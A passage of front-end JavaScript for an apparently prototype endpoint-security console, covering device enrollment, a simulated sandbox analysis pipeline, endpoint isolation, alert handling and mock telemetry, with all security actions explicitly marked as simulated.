    return;
  }
  if (name === "download") { showToast("Installer download simulated — no file was downloaded."); return; }
  if (name === "back") { e.step = "details"; refreshDrawer(); document.getElementById("enroll-name").focus(); return; }
  if (name === "another") { state.enroll = { step: "details", name: "", user: "", os: e.os, group: e.group, error: "" }; refreshDrawer(); document.getElementById("enroll-name").focus(); return; }
  if (name === "open") { const id = e.endpointId; closeDrawer(); state.deviceRange = "1"; location.hash = `endpoints/${id}`; return; }
  if (name === "checkin") {
    e.step = "waiting";
    refreshDrawer();
    overlay.querySelector("[data-close-drawer]").focus();
    setTimeout(() => {
      if (state.enroll !== e) return;
      const next = Math.max(...endpoints.map(endpoint => Number(endpoint.id.slice(3)))) + 1;
      const id = `EP-${String(next).padStart(3, "0")}`;
      const time = Date.now();
      const endpoint = { id, name: e.name, user: e.user || "Unassigned", os: e.os, group: e.group, status: "Healthy", seen: time, enrolled: time, ip: `10.24.${groupOptions.indexOf(e.group) + 2}.${(parseInt(fakeHash(e.name).slice(0, 2), 16) % 200) + 20}`, version: "2.4.1" };
      endpoints.push(endpoint);
      hardware[id] = JSON.parse(JSON.stringify(hardwareTemplates[e.os.split(" ")[0]]));
      endpointFiles[id] = [];
      telemetry[id] = [nextSample(hardware[id], { cpu: hardware[id].cpuMean, mem: hardware[id].memMean }, Math.random, time, false)];
      deviceLogs[id] = [
        { time, level: "INFO", source: "october-agent", message: "First heartbeat received by management console" },
        { time: time - 1000, level: "INFO", source: "october-agent", message: `Policy "Standard protection" applied for group ${e.group}` },
        { time: time - 2000, level: "INFO", source: "enrollment", message: `Token ${e.token} redeemed; assigned ${id}` },
        { time: time - 3000, level: "INFO", source: "installer", message: "October agent 2.4.1 installed" }
      ];
      e.endpointId = id;
      e.step = "done";
      recordActivity("Endpoint enrolled (simulated)", `${endpoint.name} · ${id}`, "monitor");
      showToast(`${endpoint.name} enrolled as ${id} (simulated).`);
      render();
      refreshDrawer();
      overlay.querySelector('[data-enroll="open"]')?.focus();
    }, 1800);
  }
}
function sampleChanged(sample, full) {
  if (route() !== "sandbox" || subRoute("sandbox")) return;
  if (full && !selectOpen) { refreshPreservingFocus(); return; }
  const cell = document.getElementById(`stage-${sample.id}`);
  if (cell) cell.outerHTML = stageCell(sample);
  const drawerCell = document.getElementById(`dstage-${sample.id}`);
  if (drawerCell) drawerCell.outerHTML = stageCell(sample, "dstage");
}
function runPipeline(sample, endpoint) {
  const durations = { Queued: 900, Retrieving: 2200, "Static analysis": 1400, Detonating: envOf(sample).timeout * 1000 / TIME_SCALE, "Post-processing": 1200 };
  let index = 0;
  const finish = () => {
    Object.assign(sample, { status: "Complete", stageProgress: 1 }, sampleProfiles[fileName(sample.path)] || cleanProfile);
    recordActivity(`Sandbox verdict: ${sample.verdict} (simulated)`, `${fileName(sample.path)} · ${sample.id}`, "flask");
    showToast(`${sample.id}: analysis complete — ${sample.verdict}. Report ${reportId(sample)} is ready.`);
    sampleChanged(sample, true);
  };
  const startStage = () => {
    sample.status = STAGES[index];
    sample.stageProgress = 0;
    sampleChanged(sample, true);
    if (sample.status === "Retrieving" && endpoint.status === "Offline") {
      setTimeout(() => {
        Object.assign(sample, { status: "Failed", error: `${endpoint.name} is offline. The agent did not respond within the retrieval window (simulated).` });
        showToast(`${sample.id}: retrieval failed — ${endpoint.name} is offline.`);
        sampleChanged(sample, true);
      }, 1500);
      return;
    }
    const began = Date.now();
    const timer = setInterval(() => {
      sample.stageProgress = Math.min(1, (Date.now() - began) / durations[sample.status]);
      if (sample.stageProgress < 1) { sampleChanged(sample, false); return; }
      clearInterval(timer);
      index++;
      if (index < STAGES.length) startStage();
      else finish();
    }, 250);
  };
  startStage();
}
function submitSample() {
  const path = state.sandboxPath.trim();
  if (!path) { showToast("Enter or choose a file path to pull."); document.getElementById("sandbox-path").focus(); return; }
  const endpoint = endpointById(state.sandboxEndpoint);
  const sha256 = fakeHash(path);
  const previous = samples.find(item => item.sha256 === sha256 && item.status === "Complete");
  sampleCounter++;
  const sample = { id: `SBX-${String(sampleCounter).padStart(4, "0")}`, endpoint: endpoint.id, path, status: "Queued", stageProgress: 0, submitted: Date.now(), sha256, size: `${(sha256.charCodeAt(0) % 9) + 1}.${sha256.charCodeAt(3) % 10} MB`, vm: state.sandboxVm === "auto" ? autoVm(endpoint) : state.sandboxVm, timeout: Number(state.sandboxTimeout), netMode: state.sandboxNetwork, interact: state.sandboxInteract };
  samples.unshift(sample);
  state.sandboxPath = "";
  recordActivity("File pull requested (simulated)", `${fileName(path)} · ${endpoint.name}`, "download");
  showToast(previous ? `${sample.id}: hash already analyzed in ${previous.id} — running a fresh detonation (simulated).` : `${sample.id}: queued — pulling ${fileName(path)} from ${endpoint.name} (simulated).`);
  render();
  runPipeline(sample, endpoint);
}
function updateSearch(element, key) {
  const selectionStart = element.selectionStart;
  state[key] = element.value;
  render();
  const replacement = document.getElementById(element.id);
  replacement.focus();
  replacement.setSelectionRange(selectionStart, selectionStart);
}

document.addEventListener("input", event => {
  if (event.target.id === "endpoint-search") updateSearch(event.target, "endpointSearch");
  if (event.target.id === "alert-search") updateSearch(event.target, "alertSearch");
  if (event.target.id === "sandbox-path") state.sandboxPath = event.target.value;
  if (event.target.id === "log-search") updateSearch(event.target, "logSearch");
  if (event.target.id?.startsWith("enroll-") && state.enroll) state.enroll[event.target.name] = event.target.value;
});
document.addEventListener("submit", event => {
  if (event.target.id === "sandbox-form") { event.preventDefault(); submitSample(); }
  if (event.target.id === "enroll-form") { event.preventDefault(); submitEnrollment(event.target); }
});
document.addEventListener("change", event => {
  const keys = { "time-range": "range", "endpoint-status": "endpointStatus", "endpoint-os": "endpointOs", "alert-severity": "alertSeverity", "alert-status": "alertStatus", "sandbox-endpoint": "sandboxEndpoint", "sandbox-vm": "sandboxVm", "sandbox-timeout": "sandboxTimeout", "sandbox-network": "sandboxNetwork", "device-range": "deviceRange", "log-level": "logLevel" };
  const key = keys[event.target.id];
  if (event.target.id === "sandbox-interact") state.sandboxInteract = event.target.checked;
  if (event.target.id?.startsWith("enroll-") && state.enroll) state.enroll[event.target.name] = event.target.value;
  if (key) {
    if (key === "sandboxEndpoint") state.sandboxPath = "";
    state[key] = event.target.value;
    render();
    document.getElementById(event.target.id).focus();
  }
});
document.addEventListener("click", event => {
  const menu = event.target.closest(".mobile-menu");
  if (menu) {
    const open = sidebar.classList.toggle("open");
    menu.setAttribute("aria-expanded", String(open));
    return;
  }
  if (event.target.closest(".top-alerts")) { location.hash = "alerts"; return; }
  if (event.target.closest("[data-route]")) {
    sidebar.classList.remove("open");
    document.querySelector(".mobile-menu").setAttribute("aria-expanded", "false");
  }
  if (event.target.closest("#live-toggle")) {
    state.live = !state.live;
    showToast(state.live ? "Live updates resumed (mock telemetry)." : "Live updates paused.");
    refreshPreservingFocus();
    document.getElementById("live-toggle").focus();
    return;
  }
  if (event.target.closest("#add-endpoint")) {
    state.enroll = { step: "details", name: "", user: "", os: "Windows 11", group: "Engineering", error: "" };
    openDrawer("enroll", "new");
    document.getElementById("enroll-name")?.focus();
    return;
  }
  const enrollAction = event.target.closest("[data-enroll]");
  if (enrollAction) { handleEnrollAction(enrollAction.dataset.enroll); return; }
  const deviceRow = event.target.closest("[data-endpoint]");
  if (deviceRow) { location.hash = `endpoints/${deviceRow.dataset.endpoint}`; return; }
  if (event.target.closest("[data-detail] a[href]")) return;
  const row = event.target.closest("[data-detail]");
  if (row) { openDrawer(row.dataset.detail, row.dataset.id); return; }
  const suggestion = event.target.closest("[data-suggest]");
  if (suggestion) {
    state.sandboxPath = suggestion.dataset.suggest;
    const input = document.getElementById("sandbox-path");
    input.value = state.sandboxPath;
    input.focus();
    return;
  }
  if (event.target.closest("[data-close-drawer]") || event.target.classList.contains("scrim")) { closeDrawer(); return; }
  const policyButton = event.target.closest("[data-policy]");
  if (policyButton) {
    const policy = policies.find(item => item.id === policyButton.dataset.policy);
    policy.enabled = !policy.enabled;
    recordActivity(`Policy ${policy.enabled ? "enabled" : "disabled"} (simulated)`, policy.name, "shield");
    render();
    document.querySelector(`[data-policy="${policy.id}"]`).focus();
    showToast(`${policy.name} ${policy.enabled ? "enabled" : "disabled"} in mock state.`);
    return;
  }
  const settingButton = event.target.closest("[data-setting]");
  if (settingButton) {
    const key = settingButton.dataset.setting;
    settings[key] = !settings[key];
    render();
    document.querySelector(`[data-setting="${key}"]`).focus();
    showToast("Preference updated in mock state.");
    return;
  }
  const action = event.target.closest("[data-action]");
  if (!action) return;
  if (action.dataset.action === "isolate") {
    const endpoint = endpointById(action.dataset.id);
    if (endpoint.status === "Isolated") {
      endpoint.status = endpoint.previousStatus;
      delete endpoint.previousStatus;
    } else {
      endpoint.previousStatus = endpoint.status;
      endpoint.status = "Isolated";
    }
    recordActivity(`Endpoint ${endpoint.status === "Isolated" ? "isolated" : "released"} (simulated)`, endpoint.name, "monitor");
    showToast(`${endpoint.name}: ${endpoint.status.toLowerCase()} in mock state.`);
  } else {
    const alert = alerts.find(item => item.id === action.dataset.id);
    alert.status = { investigate: "Investigating", resolve: "Resolved", reopen: "Open" }[action.dataset.action];
    if (alert.status === "Resolved") alert.resolved = Date.now();
    else delete alert.resolved;
    recordActivity(`Alert ${alert.status.toLowerCase()} (simulated)`, alert.id, "bell");
    showToast(`${alert.id}: ${alert.status.toLowerCase()} in mock state.`);
  }
  render();
  refreshDrawer();
  const focusTarget = overlay.querySelector("[data-close-drawer]") || main.querySelector(`[data-action="${action.dataset.action}"][data-id="${action.dataset.id}"]`);
  focusTarget?.focus();
});
document.addEventListener("click", event => {
  const action = event.target.closest("[data-analysis-action]");
  if (!action) return;
  const sample = sampleByReport(action.dataset.id);
  const kind = action.dataset.analysisAction;
  if (kind === "json") { downloadReport(sample); showToast(`Exported october-report-${reportId(sample)}.json (fictional data).`); return; }
  if (kind === "pcap" || kind === "memdump") { showToast(`${kind === "pcap" ? "PCAP" : "Memory dump"} download simulated — no capture exists in this prototype.`); return; }
  const labels = { quarantine: "File quarantined on endpoint", block: "SHA-256 added to blocklist", hunt: "Fleet-wide hash hunt started" };
  recordActivity(`${labels[action.dataset.analysisAction]} (simulated)`, `${fileName(sample.path)} · ${reportId(sample)}`, "flask");
  showToast(`${labels[action.dataset.analysisAction]} — simulated, nothing was sent.`);
  action.disabled = true;
  action.textContent = "Done (simulated)";
});
document.addEventListener("keydown", event => {
  if (event.key === "Escape") {
    if (state.drawer) closeDrawer();
    else {
      sidebar.classList.remove("open");
      document.querySelector(".mobile-menu").setAttribute("aria-expanded", "false");
    }
    return;
  }
  if (state.drawer && event.key === "Tab") {
    const focusable = [...overlay.querySelectorAll("button, a[href], input, select, [tabindex]:not([tabindex='-1'])")];
    if (event.shiftKey && document.activeElement === focusable[0]) { event.preventDefault(); focusable[focusable.length - 1].focus(); }
    else if (!event.shiftKey && document.activeElement === focusable[focusable.length - 1]) { event.preventDefault(); focusable[0].focus(); }
  }
  if ((event.key === "Enter" || event.key === " ") && event.target.matches("[data-endpoint]")) {
    event.preventDefault();
    location.hash = `endpoints/${event.target.dataset.endpoint}`;
    return;
  }
  if ((event.key === "Enter" || event.key === " ") && event.target.matches("[data-detail]")) {
    event.preventDefault();
    openDrawer(event.target.dataset.detail, event.target.dataset.id);
  }
});
window.addEventListener("hashchange", () => {
  if (state.drawer) closeDrawer();
  state.logSearch = "";
  render();
  window.scrollTo(0, 0);
  main.scrollTop = 0;
});
let selectOpen = false;
document.addEventListener("mousedown", event => { selectOpen = event.target.tagName === "SELECT"; });
document.addEventListener("focusout", event => { if (event.target.tagName === "SELECT") selectOpen = false; });
document.addEventListener("change", event => { if (event.target.tagName === "SELECT") selectOpen = false; }, true);
setInterval(() => {
  const id = route() === "endpoints" && endpointDetailId();
  const endpoint = id && endpointById(id);
  if (!endpoint || !hardware[endpoint.id] || !state.live || endpoint.status === "Offline") return;
  const points = telemetryFor(endpoint);
  const time = Date.now();
  const rand = Math.random;
  points.push(nextSample(hardware[endpoint.id], points[points.length - 1], rand, time, endpoint.status === "Isolated"));
  endpoint.seen = time;
  if (rand() < .3) {
    const [level, source, message] = logTemplates[Math.floor(rand() * logTemplates.length)];
    logsFor(endpoint).unshift({ time, level, source, message });
  }
  if (!state.drawer && !selectOpen) refreshPreservingFocus();
}, 5000);
render();
